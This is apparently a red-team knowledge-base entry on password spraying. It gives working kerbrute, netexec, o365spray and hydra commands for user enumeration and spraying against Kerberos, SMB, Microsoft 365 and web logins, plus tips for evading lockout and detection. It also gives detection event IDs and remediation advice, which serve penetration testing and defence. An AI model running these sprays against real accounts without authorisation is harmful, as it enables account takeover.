---
id: IA-PASSWORD-SPRAYING
title: "Password Spraying"
category: initial-access
attack: ["T1110.003"]
platforms: ["ad", "windows", "cloud", "network", "web"]
tags: ["password-spraying", "kerberos", "smb", "o365"]
tools: ["kerbrute", "netexec", "hydra", "o365spray"]
risk: medium
---
# Password Spraying

> **ATT&CK:** T1110.003 · **Category:** Initial Access · **Platforms:** ad, windows, cloud, network, web · **OPSEC risk:** medium

## Overview

Password spraying inverts classic brute force: it tries one or a few common passwords against a large list of accounts, staying under lockout thresholds. On engagements it is the go-to first move once you have a valid username list (OSINT, LinkedIn naming conventions, or enumeration) and an exposed authentication surface such as SMB/Kerberos, OWA/EWS, Microsoft 365, VPN, or a web login. A single weak seasonal password (e.g. Autumn2025!) frequently yields a foothold.

## Commands

```bash
# Validate which usernames actually exist via Kerberos pre-auth before spraying, to minimize lockout risk.
kerbrute userenum -d <DOMAIN> --dc <TARGET> users.txt
# Spray a single password across the user list over Kerberos; quiet because it never opens an SMB session.
kerbrute passwordspray -d <DOMAIN> --dc <TARGET> users.txt '<PASSWORD>'
# Spray over SMB; --continue-on-success keeps going past the first hit so you map every account reusing that password.
netexec smb <TARGET> -u users.txt -p '<PASSWORD>' --continue-on-success
# Spray Microsoft 365 / Entra ID; --count caps attempts per user per window and --lockout is the reset time in minutes, together respecting smart lockout.
o365spray --spray -U users.txt -p '<PASSWORD>' --count 1 --lockout 5 --domain <DOMAIN>
# Spray a web login form; set the F= failure string to match the app's wrong-password response.
hydra -L users.txt -p '<PASSWORD>' <TARGET> https-post-form "/login:user=^USER^&pass=^PASS^:F=Login failed"
```

## Detection & OPSEC

Spraying generates failed-logon telemetry fanned across many accounts from one source. On-prem DCs log Event ID 4771 (Kerberos pre-auth failed, failure code 0x18) for Kerberos sprays, 4625 and 4776 for NTLM/SMB, and 4740 if you trip a lockout. Microsoft 365 records failures in the Entra ID sign-in logs (error 50126) and raises password-spray / unfamiliar-sign-in risk detections in Identity Protection. The canonical detection is 'many failures spanning many distinct accounts from one IP in a short window,' not per-account failures. Kerbrute is quieter than SMB (no session) but AS-REQ bursts still show in 4768/4771. Observe the lockout policy first, stay under threshold, add jitter, and distribute source IPs to blend in.

## Remediation

Enforce phishing-resistant MFA on every external auth surface (VPN, OWA, M365, Citrix) so a correct-password spray still fails. Deploy Entra ID smart lockout / an on-prem account-lockout policy and ban weak and seasonal passwords via Azure AD Password Protection or an equivalent banned-password list. Disable legacy/basic authentication protocols that bypass MFA and require conditional access. Alert on a threshold of 4625/4771 failures across many distinct accounts from one source in a short window, and on 4740 lockout spikes.

## References

- https://attack.mitre.org/techniques/T1110/003/
- https://github.com/ropnop/kerbrute
- https://www.netexec.wiki/

